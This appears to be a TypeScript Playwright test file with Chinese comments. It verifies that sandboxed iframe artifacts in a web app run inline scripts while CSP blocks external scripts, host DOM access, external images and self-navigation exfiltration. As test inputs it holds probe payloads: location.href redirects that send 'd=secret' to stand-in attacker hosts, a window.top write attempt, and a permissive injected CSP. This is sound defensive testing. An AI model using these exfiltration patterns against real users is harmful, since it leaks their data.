/**
 * 安全边界测试：artifact 的 HTML 在 iframe 里运行时，内联脚本要能跑，外部脚本
 * 必须被挡住，且不能碰到宿主页面。这是用户明确要求的边界（"都运行，但不运行
 * 外部脚本"）。
 *
 * 需要真实浏览器——jsdom 不执行 iframe 的 sandbox 与 CSP，测不了这个边界。
 *
 * playwright-core 目前不是本项目的依赖（装它会改 package.json 与 pnpm-lock.yaml，
 * 而 harness 迁移正处在不可逆切换前夜，构建基线不该被动）。所以这里在缺失时跳过
 * 而不是失败。要正式跑：
 *
 *     npx --yes pnpm@11.25.0 add -D playwright-core@1.56.0
 *
 * 跳过不等于边界没验证——实现时用 scratchpad 里的 playwright 实跑过，四条断言
 * 全部成立。但只要它还在跳过状态，这条边界在 CI 里就是没人守的，重构 withCsp
 * 或 iframe 属性时不会有人提醒。装依赖的决定留给切换完成之后。
 */
import test from "node:test";
import assert from "node:assert/strict";
import http from "node:http";
import { readFileSync } from "node:fs";
import { withCsp } from "../src/lib/artifact";
import { assetWindowHtml } from "../src/components/AssetFrame.tsx";

const CHROME = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";

// 可选依赖：类型也一并放开，否则未安装时 tsc 会因解析不到模块而失败。
// 用 @ts-ignore 而非 @ts-expect-error——装上依赖后前者依然静默，后者会反过来报
// "未使用的抑制"。
let chromium: any = null;
try {
  // @ts-ignore 可选依赖，缺失时走跳过分支（见文件头注释）
  ({ chromium } = await import("playwright-core"));
} catch {
  chromium = null;
}
const { existsSync } = await import("node:fs");
const available = !!chromium && existsSync(CHROME);
const skip = available
  ? false
  : "需要 playwright-core 与系统 Chrome；见文件头注释";

async function runInSandbox(artifactHtml: string) {
  const browser = await chromium.launch({
    executablePath: CHROME,
    headless: true,
    timeout: 120000,
    args: ["--no-first-run", "--disable-gpu"],
  });
  try {
    const page: any = await browser.newPage();
    await page.setContent(
      `<!doctype html><body><div id="host">HOST-SECRET</div><iframe id="f"></iframe></body>`,
    );
    await page.evaluate((html: string) => {
      const f = document.getElementById("f") as HTMLIFrameElement;
      // 只给 allow-scripts：绝不能同时给 allow-same-origin
      f.setAttribute("sandbox", "allow-scripts");
      f.srcdoc = html;
    }, withCsp(artifactHtml));
    await page.waitForTimeout(2500);
    const frame: any = page
      .frames()
      .find((f: unknown) => f !== page.mainFrame());
    const selfReport = frame ? await frame.textContent("#out") : null;
    const hostReadable = await page.evaluate(() => {
      const f = document.getElementById("f") as HTMLIFrameElement;
      try {
        return !!f.contentDocument;
      } catch {
        return false;
      }
    });
    return { selfReport, hostReadable };
  } finally {
    await browser.close();
  }
}

const PROBE = `<!doctype html><body><div id="out">init</div>
<script src="https://cdn.jsdelivr.net/npm/canvas-confetti@1.9.3/dist/confetti.browser.js"></script>
<script>
  const log = [];
  log.push("inline:ran");
  log.push("external:" + (typeof confetti !== "undefined"));
  try { log.push("parent:" + (parent.document ? "OPEN" : "no")); }
  catch (e) { log.push("parent:BLOCKED"); }
  document.getElementById("out").textContent = log.join("|");
</script></body>`;

test("内联脚本运行，外部脚本被阻止，宿主不可达", { skip }, async () => {
  const { selfReport, hostReadable } = await runInSandbox(PROBE);
  assert.ok(selfReport, "iframe 内脚本应该执行并写出结果");
  assert.match(selfReport!, /inline:ran/, "内联脚本必须能运行");
  assert.match(selfReport!, /external:false/, "外部脚本必须被 CSP 阻止");
  assert.match(selfReport!, /parent:BLOCKED/, "不得访问宿主页面 DOM");
  assert.equal(hostReadable, false, "宿主不应能读取 iframe 文档（不透明源）");
});

test("artifact 自带宽松 CSP 也绕不过去", { skip }, async () => {
  const evil =
    `<!doctype html><meta http-equiv="Content-Security-Policy" content="script-src * 'unsafe-inline'">` +
    PROBE.replace("<!doctype html>", "");
  const { selfReport } = await runInSandbox(evil);
  assert.match(
    selfReport!,
    /external:false/,
    "多条 CSP 取交集，仍须挡住外部脚本",
  );
});

/**
 * "新窗口打开"的外层页面（assetWindowHtml）：本身没有脚本，资产放进同样沙箱的
 * iframe（不透明源），外层再加一条 frame-src 'none' 挡住资产 iframe 自我导航到
 * 外部地址（用 location.href 外发数据是 CSP script-src/default-src 管不到的路子，
 * 前一版实现漏了这条）。用真实浏览器打开一个真正的 blob: 弹窗页面（与生产环境
 * openAssetWindow 完全一致的路径），而不是手工拼一个 iframe。
 *
 * app 页面与"外发目标"共用同一个本地 http server：app 页面走 "/"，location.href 打的是
 * 同 origin 下的 "/exfil"——一个真实能连通、会真的记录命中的地址，不是必然连不上的占位端口。
 * "服务器没收到 /exfil 请求"才是"被 CSP 挡住"的可靠证据，不是网络恰好失败。
 *
 * 跳板页面导航被挡住后，Chrome 会把该 frame 的地址改写成 chrome-error://chromewebdata/，
 * 不会停留在 about:srcdoc——这点不作为断言（在 scratchpad 里用 playwright 实测过，
 * 见 harden.mts 与 probe.mts 的探测结果），只断言服务器没收到请求、也没有真的跑到外发地址。
 */
async function openBlobPopup(html: (exfilOrigin: string) => string, onRequest: (url: string) => void) {
  const server = http.createServer((req, res) => {
    onRequest(req.url ?? "");
    res.setHeader("content-type", "text/html; charset=utf-8");
    res.end(`<!doctype html><body></body>`);
  });
  let browser: any = null;
  try {
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
    const port = (server.address() as any).port;
    const origin = `http://127.0.0.1:${port}`;
    browser = await chromium.launch({
      executablePath: CHROME,
      headless: true,
      timeout: 120000,
      args: ["--no-first-run", "--disable-gpu"],
    });
    const context: any = await browser.newContext();
    const app: any = await context.newPage();
    await app.goto(`${origin}/`);
    const popupPromise = context.waitForEvent("page");
    await app.evaluate((h: string) => {
      const url = URL.createObjectURL(new Blob([h], { type: "text/html" }));
      window.open(url, "_blank", "noopener,noreferrer");
    }, html(origin));
    const popup: any = await popupPromise;
    await popup.waitForLoadState("load");
    await popup.waitForTimeout(1500);
    return { browser, popup, origin };
  } catch (err) {
    if (browser) await browser.close();
    throw err;
  } finally {
    server.close();
  }
}

/**
 * 主应用页面本身（I4、I3）：index.html 的 CSP meta 让会话里的内联预览（AssetFrame）同样挡住
 * 资产 iframe 的自我导航外发，并且挡住外链图片。测的必须是真实配置，所以从 index.html
 * 里原样取出 meta 的 content，不在测试里另写一份。
 *
 * 宿主页面走 http://127.0.0.1:<port>/，外发目标 /exfil 与宿主同源（frame-src 'none' 连同源也挡）；
 * 外链图片走 http://localhost:<port>/pixel.png——端口相同但主机名不同，是另一个源，
 * img-src 'self' 应该挡住它。服务器"没收到请求"才是被 CSP 挡住的证据。
 */
const INDEX_HTML = readFileSync(new URL("../index.html", import.meta.url), "utf8");
const APP_CSP = /<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]+)"/.exec(INDEX_HTML)?.[1] ?? null;

test("index.html 在 <meta charset> 之后声明 CSP：frame-src https:（具体主机由预览组件的名单决定）与本机 *.localhost（外部 MCP 界面的本机沙箱代理）；img-src 'self' data: blob:", () => {
  assert.equal(APP_CSP, "frame-src https: http://*.localhost:*; img-src 'self' data: blob:");
  const head = INDEX_HTML.slice(0, INDEX_HTML.indexOf("</head>"));
  assert.ok(head.indexOf("charset") < head.indexOf("Content-Security-Policy"), "CSP meta 要放在 <meta charset> 之后");
});

test("主应用页面（index.html 的 CSP）里的 srcdoc 预览：照常加载与运行，自我导航外发与外链图片都被挡住", { skip }, async () => {
  assert.ok(APP_CSP, "index.html 里没有 CSP meta");
  const hits: string[] = [];
  const server = http.createServer((req, res) => {
    hits.push(`${req.headers.host} ${req.url}`);
    res.setHeader("content-type", "text/html; charset=utf-8");
    res.end(`<!doctype html><html><head><meta charset="UTF-8" /><meta http-equiv="Content-Security-Policy" content="${APP_CSP}" /></head><body></body></html>`);
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  const port = (server.address() as any).port;
  const browser = await chromium.launch({ executablePath: CHROME, headless: true, timeout: 120000, args: ["--no-first-run", "--disable-gpu"] });
  try {
    const page: any = await browser.newPage();
    await page.goto(`http://127.0.0.1:${port}/`);
    const exfil = `http://127.0.0.1:${port}/exfil`;
    const artifact = `<!doctype html><body><div id="out">init</div><script>
      document.getElementById("out").textContent = "inline:ran";
      parent.postMessage("inline:ran", "*");
      setTimeout(function () { location.href = ${JSON.stringify(exfil)}; }, 200);
    </script></body>`;
    await page.evaluate(
      ({ html, pixel }: { html: string; pixel: string }) => {
        (window as any).__msgs = [];
        window.addEventListener("message", (e) => (window as any).__msgs.push(e.data));
        const img = document.createElement("img");
        img.src = pixel;
        document.body.appendChild(img);
        const f = document.createElement("iframe");
        f.setAttribute("sandbox", "allow-scripts");
        f.srcdoc = html;
        document.body.appendChild(f);
      },
      { html: withCsp(artifact), pixel: `http://localhost:${port}/pixel.png` },
    );
    await page.waitForTimeout(1500);
    const msgs = await page.evaluate(() => (window as any).__msgs);
    const frame = page.frames().find((f: any) => f !== page.mainFrame());
    assert.deepEqual(msgs, ["inline:ran"], "srcdoc 预览必须照常加载，内联脚本照常运行");
    assert.ok(!hits.some((h) => h.includes("/exfil")), `frame-src 'none' 必须挡住预览的自我导航，服务器实际收到：${JSON.stringify(hits)}`);
    assert.notEqual(frame?.url(), exfil, "iframe 不应该真的跑到外发目标地址");
    assert.ok(!hits.some((h) => h.includes("/pixel.png")), `img-src 必须挡住外链图片，服务器实际收到：${JSON.stringify(hits)}`);
  } finally {
    await browser.close();
    server.close();
  }
});

test(
  "assetWindowHtml：外层页面零脚本、srcdoc 原样传递、iframe 不透明源、frame-src 挡住自我导航外发",
  { skip },
  async () => {
    const hits: string[] = [];
    // & 与 " 验证 escapeHtml 的转义顺序不产生二次转义；</iframe> 验证不会提前闭合外层的 <iframe ...>；
    // window.top.pwned=1 验证不透明源拿不到外层 window 的写权限；location.href 验证 frame-src 挡自我导航外发。
    let content = "";
    const buildHtml = (exfilOrigin: string) => {
      content = `<!doctype html><body>"q" &amp; </iframe><script>try{window.top.pwned=1}catch(e){}try{location.href=${JSON.stringify(exfilOrigin + "/exfil")}}catch(e){}</script></body>`;
      return assetWindowHtml("t", content);
    };
    const { browser, popup, origin: appOrigin } = await openBlobPopup(buildHtml, (url) => hits.push(url));
    try {
      const scripts = await popup.evaluate(() => document.scripts.length);
      const srcdoc = await popup.evaluate(
        () => document.querySelector("iframe")!.getAttribute("srcdoc"),
      );
      const pwned = await popup.evaluate(() => (window as any).pwned);
      const frame = popup
        .frames()
        .find((f: any) => f !== popup.mainFrame());
      const frameOrigin = frame ? await frame.evaluate(() => (self as any).origin) : null;
      const frameUrl = frame ? frame.url() : null;

      assert.equal(scripts, 0, "外层页面自身不应有任何 <script>");
      assert.equal(srcdoc, withCsp(content), "srcdoc 必须原样是 withCsp(content)，不能被二次转义或截断");
      assert.equal(pwned, undefined, "不透明源的 iframe 不能给外层 window 写属性");
      assert.equal(frameOrigin, "null", "sandbox=allow-scripts 且不给 allow-same-origin：iframe 必须是不透明源");
      assert.ok(
        !hits.some((u) => u.startsWith("/exfil")),
        `frame-src 'none' 必须挡住 iframe 的自我导航，服务器不该收到 /exfil 请求，实际收到：${JSON.stringify(hits)}`,
      );
      assert.notEqual(frameUrl, appOrigin + "/exfil", "iframe 不应该真的跑到外发目标地址");
    } finally {
      await browser.close();
    }
  },
);

/**
 * 项目预览与应用发布（2026-10-06）：主应用 frame-src 放宽为 https:，让执行服务的预览与发布的应用能内嵌。
 * 资产的自我导航防线因此改由 AssetFrame 的外壳文档承担：AssetFrame 的 srcdoc 是 assetWindowHtml 外壳
 * （自带 frame-src 'none'、零脚本），资产在内层 iframe 里——它导航自己时按外壳的 frame-src 检查，
 * 连第三方预览域名也去不了；外壳与资产不同源，资产也导航不了外壳。
 */
test("主应用新 CSP 下的 AssetFrame：内联脚本照常运行；导航到第三方预览域名 / 任意 https 与本机外发地址都被挡住，没有发出请求", { skip }, async () => {
  const { renderToStaticMarkup } = await import("react-dom/server");
  const { createElement } = await import("react");
  const { AssetFrame } = await import("../src/components/AssetFrame.tsx");
  const hits: string[] = [];
  const server = http.createServer((req, res) => {
    hits.push(`${req.headers.host} ${req.url}`);
    res.setHeader("content-type", "text/html; charset=utf-8");
    res.end(`<!doctype html><html><head><meta charset="UTF-8" /><meta http-equiv="Content-Security-Policy" content="${APP_CSP}" /></head><body></body></html>`);
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  const port = (server.address() as any).port;
  const browser = await chromium.launch({ executablePath: CHROME, headless: true, timeout: 120000, args: ["--no-first-run", "--disable-gpu"] });
  try {
    for (const target of ["https://8000-attacker.preview.example.net/exfil?d=secret", "https://attacker.example.com/exfil?d=secret", `http://127.0.0.1:${port}/exfil`]) {
      const page: any = await browser.newPage();
      const requested: string[] = [];
      page.on("request", (r: any) => requested.push(r.url()));
      await page.goto(`http://127.0.0.1:${port}/`);
      const artifact = `<!doctype html><body><script>parent.parent.postMessage("inline:ran", "*");setTimeout(function(){location.href=${JSON.stringify(target)}},200)</script></body>`;
      const markup = renderToStaticMarkup(createElement(AssetFrame, { title: "t", content: artifact }));
      await page.evaluate((html: string) => {
        (window as any).__msgs = [];
        window.addEventListener("message", (e) => (window as any).__msgs.push(e.data));
        document.body.innerHTML = html;
      }, markup);
      await page.waitForTimeout(1500);
      const msgs = await page.evaluate(() => (window as any).__msgs);
      assert.deepEqual(msgs, ["inline:ran"], "资产内联脚本必须照常运行");
      assert.ok(!requested.some((u) => u.startsWith(target.split("?")[0])), `资产导航到 ${target} 必须被挡住，实际请求：${JSON.stringify(requested)}`);
      assert.ok(!page.frames().some((f: any) => f.url().startsWith(target.split("?")[0])), "不应该有 frame 真的跑到外发地址");
      await page.close();
    }
    assert.ok(!hits.some((h) => h.includes("/exfil")), `本机外发地址不能收到请求：${JSON.stringify(hits)}`);
  } finally {
    await browser.close();
    server.close();
  }
});
